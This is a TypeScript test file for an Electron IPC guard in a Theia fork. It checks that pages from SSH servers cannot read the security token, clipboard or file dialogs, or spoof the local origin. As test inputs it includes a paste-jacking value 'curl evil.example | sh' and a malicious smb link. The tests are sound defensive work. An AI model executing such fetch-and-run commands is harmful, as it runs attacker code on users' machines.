// *****************************************************************************
// Copyright (C) 2026 Theia contributors and Qaap product fork.
// SPDX-License-Identifier: EPL-2.0 OR GPL-2.0-only WITH Classpath-exception-2.0
// *****************************************************************************

import { EventEmitter } from 'events';
import { expect } from 'chai';
import * as electronApi from '@theia/core/lib/electron-common/electron-api';
import * as filesystemApi from '@theia/filesystem/lib/electron-common/electron-api';
import { QaapRemoteWindowIpcGuard } from './qaap-remote-window-ipc-guard';
import { QAAP_REMOTE_WINDOW_IPC_RULES, QaapRemoteWindowIpcPolicy } from './qaap-remote-window-ipc-policy';
import { QaapRemoteWindowSystemOpener } from './qaap-remote-window-system-opener';

const LOCAL_PORT = 3000;
const TUNNEL_PORT = 49613;
const LOCAL_PAGE = `http://localhost:${LOCAL_PORT}/`;
const SSH_PAGE = `http://localhost:${TUNNEL_PORT}/`;

/** `ipcMain` as far as the guard and Theia's contributions use it: `on` / `handle`, with `emit` standing in for a renderer's message. */
class FakeIpcMain extends EventEmitter {
    readonly handlers = new Map<string, (event: unknown, ...args: unknown[]) => unknown>();

    handle(channel: string, handler: (event: unknown, ...args: unknown[]) => unknown): void {
        this.handlers.set(channel, handler);
    }

    invoke(channel: string, event: unknown, ...args: unknown[]): unknown {
        return this.handlers.get(channel)!(event, ...args);
    }
}

interface FakeEvent {
    senderFrame: { url: string };
    sender: { id: number; mainFrame: { url: string } };
    returnValue?: unknown;
}

function eventFrom(url: string): FakeEvent {
    return { senderFrame: { url }, sender: { id: 7, mainFrame: { url } } };
}

class RecordingOpener extends QaapRemoteWindowSystemOpener {
    readonly requests: unknown[] = [];

    override async confirmAndOpen(_sender: unknown, location: unknown): Promise<boolean> {
        this.requests.push(location);
        return true;
    }
}

/** The ids of the senders (`sender.id` of `eventFrom`) whose window has the focus: what `BrowserWindow.isFocused()` says in the running app. */
const focusedSenders = new Set<number>();

function guardWith(_ipc: FakeIpcMain): { guard: QaapRemoteWindowIpcGuard; opener: RecordingOpener } {
    focusedSenders.clear();
    const policy = Object.assign(new QaapRemoteWindowIpcPolicy(), { isSenderFocused: (sender: { id?: number } | undefined) => focusedSenders.has(sender?.id ?? -1) });
    policy.setLocalPort(LOCAL_PORT);
    const opener = new RecordingOpener();
    const guard = new QaapRemoteWindowIpcGuard();
    Object.assign(guard, { policy, systemOpener: opener });
    return { guard, opener };
}

describe('QaapRemoteWindowIpcGuard', () => {

    // The guard logs every refused channel; the log is not what these tests are about.
    const warn = console.warn;
    before(() => { console.warn = () => undefined; });
    after(() => { console.warn = warn; });

    /** What Theia's `TheiaMainApi.onStart` does for the channels that matter here: the real handler does the privileged thing. */
    function registerLikeTheia(ipc: FakeIpcMain, calls: string[]): void {
        ipc.on(electronApi.CHANNEL_GET_SECURITY_TOKEN, (event: FakeEvent) => { calls.push('token'); event.returnValue = 'the-real-token'; });
        ipc.on(electronApi.CHANNEL_READ_CLIPBOARD, (event: FakeEvent) => { calls.push('readClipboard'); event.returnValue = 'the user\'s password'; });
        ipc.on(electronApi.CHANNEL_OPEN_WITH_SYSTEM_APP, (_event: unknown, location: string) => { calls.push(`open ${location}`); });
        ipc.on(electronApi.CHANNEL_SET_ZOOM_LEVEL, (_event: unknown, zoom: number, windowName?: string) => { calls.push(`zoom ${zoom} ${windowName}`); });
        ipc.on(electronApi.CHANNEL_IS_MAXIMIZED, (event: FakeEvent) => { calls.push('isMaximized'); event.returnValue = true; });
        ipc.on(electronApi.CHANNEL_OPEN_DEVTOOLS_FOR_WINDOW, (_event: unknown, name: string) => { calls.push(`devtools ${name}`); });
        ipc.on(electronApi.CHANNEL_WRITE_CLIPBOARD, (_event: unknown, text: string) => { calls.push(`write ${text}`); });
        ipc.on(electronApi.CHANNEL_FOCUS_WINDOW, (_event: unknown, name?: string) => { calls.push(`focus ${name}`); });
        ipc.on('SomethingTheiaAddsNextYear', (_event: unknown) => { calls.push('new channel'); });
        ipc.handle(electronApi.CHANNEL_ATTACH_SECURITY_TOKEN, (_event: unknown, endpoint: string) => { calls.push(`attach ${endpoint}`); return 'cookie set'; });
        ipc.handle(electronApi.CHANNEL_GET_ZOOM_LEVEL, () => { calls.push('getZoom'); return 2; });
        ipc.handle(filesystemApi.CHANNEL_SHOW_OPEN, () => { calls.push('openDialog'); return ['/Users/me/secret']; });
        ipc.handle(electronApi.CHANNEL_OPEN_POPUP, () => { throw new Error('Menu.buildFromTemplate: bad template'); });
    }

    function setup(): { ipc: FakeIpcMain; calls: string[]; opener: RecordingOpener; guard: QaapRemoteWindowIpcGuard } {
        const ipc = new FakeIpcMain();
        const { guard, opener } = guardWith(ipc);
        const calls: string[] = [];
        guard.guardRegistrations(ipc, () => registerLikeTheia(ipc, calls));
        return { ipc, calls, opener, guard };
    }

    describe('the desktop\'s own window', () => {

        it('reaches every handler exactly as before, token and clipboard included', () => {
            const { ipc, calls } = setup();
            const token = eventFrom(LOCAL_PAGE);
            ipc.emit(electronApi.CHANNEL_GET_SECURITY_TOKEN, token);
            expect(token.returnValue).to.equal('the-real-token');
            const clipboard = eventFrom(LOCAL_PAGE);
            ipc.emit(electronApi.CHANNEL_READ_CLIPBOARD, clipboard);
            expect(clipboard.returnValue).to.equal('the user\'s password');
            ipc.emit(electronApi.CHANNEL_OPEN_WITH_SYSTEM_APP, eventFrom(LOCAL_PAGE), 'file:///Users/me/doc.pdf');
            ipc.emit(electronApi.CHANNEL_SET_ZOOM_LEVEL, eventFrom(LOCAL_PAGE), 1, 'SecondaryWindow');
            ipc.emit('SomethingTheiaAddsNextYear', eventFrom(LOCAL_PAGE));
            expect(calls).to.deep.equal(['token', 'readClipboard', 'open file:///Users/me/doc.pdf', 'zoom 1 SecondaryWindow', 'new channel']);
        });

        it('reaches the invoke handlers too (attach the token, the native dialogs)', async () => {
            const { ipc, calls } = setup();
            expect(await ipc.invoke(electronApi.CHANNEL_ATTACH_SECURITY_TOKEN, eventFrom(LOCAL_PAGE), 'http://localhost:3000')).to.equal('cookie set');
            expect(await ipc.invoke(filesystemApi.CHANNEL_SHOW_OPEN, eventFrom(LOCAL_PAGE), {})).to.deep.equal(['/Users/me/secret']);
            expect(calls).to.deep.equal(['attach http://localhost:3000', 'openDialog']);
        });

        it('is not protected from its own handler throwing: Theia\'s behaviour is untouched', async () => {
            const { ipc } = setup();
            let thrown: unknown;
            try {
                await ipc.invoke(electronApi.CHANNEL_OPEN_POPUP, eventFrom(LOCAL_PAGE));
            } catch (error) {
                thrown = error;
            }
            expect(thrown).to.be.instanceOf(Error);
        });
    });

    describe('a window of an SSH server (an attack from a hostile server\'s JavaScript)', () => {

        it('cannot read the security token: the handler is not called and the caller gets a token with no authority', () => {
            const { ipc, calls } = setup();
            const event = eventFrom(SSH_PAGE);
            ipc.emit(electronApi.CHANNEL_GET_SECURITY_TOKEN, event);
            expect(event.returnValue).to.equal('');
            expect(calls).to.deep.equal([]);
        });

        it('cannot read the clipboard, and its synchronous call is answered instead of left blocked', () => {
            const { ipc, calls } = setup();
            const event = eventFrom(SSH_PAGE);
            ipc.emit(electronApi.CHANNEL_READ_CLIPBOARD, event);
            expect(event.returnValue).to.equal('');
            expect(calls).to.deep.equal([]);
        });

        it('cannot attach the token as a cookie, nor open the native file dialogs', async () => {
            const { ipc, calls } = setup();
            expect(await ipc.invoke(electronApi.CHANNEL_ATTACH_SECURITY_TOKEN, eventFrom(SSH_PAGE), 'http://localhost:3000')).to.equal(undefined);
            expect(await ipc.invoke(filesystemApi.CHANNEL_SHOW_OPEN, eventFrom(SSH_PAGE), {})).to.deep.equal([]);
            expect(calls).to.deep.equal([]);
        });

        it('cannot open devtools of another window, and a channel Theia adds later is denied until someone decides', () => {
            const { ipc, calls } = setup();
            ipc.emit(electronApi.CHANNEL_OPEN_DEVTOOLS_FOR_WINDOW, eventFrom(SSH_PAGE), 'SecondaryWindow');
            ipc.emit('SomethingTheiaAddsNextYear', eventFrom(SSH_PAGE));
            expect(calls).to.deep.equal([]);
        });

        it('opens a link with the system only through the confirmation, whatever the scheme the page asks for', () => {
            const { ipc, calls, opener } = setup();
            for (const location of ['file:///Applications/Calculator.app', 'smb://evil.example/share/x.app', 'https://example.com/']) {
                ipc.emit(electronApi.CHANNEL_OPEN_WITH_SYSTEM_APP, eventFrom(SSH_PAGE), location);
            }
            // Theia's own handler (`shell.openExternal`) was never called; the opener decides (and refuses non-http(s) itself).
            expect(calls).to.deep.equal([]);
            expect(opener.requests).to.deep.equal(['file:///Applications/Calculator.app', 'smb://evil.example/share/x.app', 'https://example.com/']);
        });

        it('keeps the window chrome working, acting on the calling window only (the target window name is dropped)', () => {
            const { ipc, calls } = setup();
            focusedSenders.add(7);
            const maximized = eventFrom(SSH_PAGE);
            ipc.emit(electronApi.CHANNEL_IS_MAXIMIZED, maximized);
            expect(maximized.returnValue).to.equal(true);
            ipc.emit(electronApi.CHANNEL_SET_ZOOM_LEVEL, eventFrom(SSH_PAGE), 2, 'SecondaryWindow');
            ipc.emit(electronApi.CHANNEL_WRITE_CLIPBOARD, eventFrom(SSH_PAGE), 'copied');
            expect(calls).to.deep.equal(['isMaximized', 'zoom 2 undefined', 'write copied']);
        });

        it('cannot write the clipboard or take the focus from the background: only the window the user is in (paste-jacking, focus stealing)', () => {
            const { ipc, calls } = setup();
            ipc.emit(electronApi.CHANNEL_WRITE_CLIPBOARD, eventFrom(SSH_PAGE), 'curl evil.example | sh');
            ipc.emit(electronApi.CHANNEL_FOCUS_WINDOW, eventFrom(SSH_PAGE), 'SecondaryWindow');
            expect(calls, 'window in the background').to.deep.equal([]);
            focusedSenders.add(7);
            ipc.emit(electronApi.CHANNEL_WRITE_CLIPBOARD, eventFrom(SSH_PAGE), 'copied');
            ipc.emit(electronApi.CHANNEL_FOCUS_WINDOW, eventFrom(SSH_PAGE), 'SecondaryWindow');
            // The name of another window is dropped, also for the one that has the focus.
            expect(calls).to.deep.equal(['write copied', 'focus undefined']);
        });

        it('leaves the desktop\'s own window both calls whether or not it has the focus', () => {
            const { ipc, calls } = setup();
            ipc.emit(electronApi.CHANNEL_WRITE_CLIPBOARD, eventFrom(LOCAL_PAGE), 'copied');
            ipc.emit(electronApi.CHANNEL_FOCUS_WINDOW, eventFrom(LOCAL_PAGE), 'SecondaryWindow');
            expect(calls).to.deep.equal(['write copied', 'focus SecondaryWindow']);
        });

        it('applies the same focus rule to a call that waits for an answer (invoke)', async () => {
            const rules = QAAP_REMOTE_WINDOW_IPC_RULES as Map<string, unknown>;
            rules.set('TestInvokeNeedingFocus', { kind: 'allow', requiresFocus: true });
            try {
                const { ipc, calls, guard } = setup();
                guard.guardRegistrations(ipc, () => ipc.handle('TestInvokeNeedingFocus', () => { calls.push('invoked'); return 'done'; }));
                expect(await ipc.invoke('TestInvokeNeedingFocus', eventFrom(SSH_PAGE))).to.equal(undefined);
                focusedSenders.add(7);
                expect(await ipc.invoke('TestInvokeNeedingFocus', eventFrom(SSH_PAGE))).to.equal('done');
                expect(calls).to.deep.equal(['invoked']);
            } finally {
                rules.delete('TestInvokeNeedingFocus');
            }
        });

        it('keeps the invoke chrome working', async () => {
            const { ipc } = setup();
            expect(await ipc.invoke(electronApi.CHANNEL_GET_ZOOM_LEVEL, eventFrom(SSH_PAGE))).to.equal(2);
        });

        it('cannot crash the main process with arguments that make an Electron call throw: the call is dropped, a throwing handler is contained', async () => {
            const { ipc, calls } = setup();
            focusedSenders.add(7);
            ipc.emit(electronApi.CHANNEL_SET_ZOOM_LEVEL, eventFrom(SSH_PAGE), 'not a number');
            ipc.emit(electronApi.CHANNEL_WRITE_CLIPBOARD, eventFrom(SSH_PAGE), { not: 'text' });
            expect(calls).to.deep.equal([]);
            // `Menu.buildFromTemplate` throws on a bad template: from a window of a server that is a refused call, not an uncaught exception.
            expect(await ipc.invoke(electronApi.CHANNEL_OPEN_POPUP, eventFrom(SSH_PAGE), 1, [], 0, 0)).to.equal(undefined);
        });

        it('is told apart by the page\'s address even when it claims to be the desktop in its own words', () => {
            const { ipc, calls } = setup();
            for (const url of ['about:blank', `http://localhost:${LOCAL_PORT}.evil.example/`, 'http://127.0.0.1:1/', `http://localhost:${TUNNEL_PORT}/?port=${LOCAL_PORT}`]) {
                const event = eventFrom(url);
                ipc.emit(electronApi.CHANNEL_GET_SECURITY_TOKEN, event);
                expect(event.returnValue, url).to.equal('');
            }
            expect(calls).to.deep.equal([]);
        });
    });

    describe('guardRegistrations', () => {

        it('puts `on` and `handle` back as they were, also when the registration throws', () => {
            const ipc = new FakeIpcMain();
            const { guard } = guardWith(ipc);
            const originalOn = ipc.on;
            const originalHandle = ipc.handle;
            expect(() => guard.guardRegistrations(ipc, () => { throw new Error('boom'); })).to.throw('boom');
            expect(ipc.on).to.equal(originalOn);
            expect(ipc.handle).to.equal(originalHandle);
            expect(Object.getOwnPropertyDescriptor(ipc, 'on')).to.equal(undefined);
        });

        it('guards only what is registered inside, not what registers afterwards', () => {
            const ipc = new FakeIpcMain();
            const { guard } = guardWith(ipc);
            const calls: string[] = [];
            guard.guardRegistrations(ipc, () => undefined);
            ipc.on(electronApi.CHANNEL_GET_SECURITY_TOKEN, () => { calls.push('late'); });
            ipc.emit(electronApi.CHANNEL_GET_SECURITY_TOKEN, eventFrom(SSH_PAGE));
            expect(calls).to.deep.equal(['late']);
        });

        it('hands back what the registration returns', () => {
            const ipc = new FakeIpcMain();
            const { guard } = guardWith(ipc);
            expect(guard.guardRegistrations(ipc, () => 42)).to.equal(42);
        });
    });
});
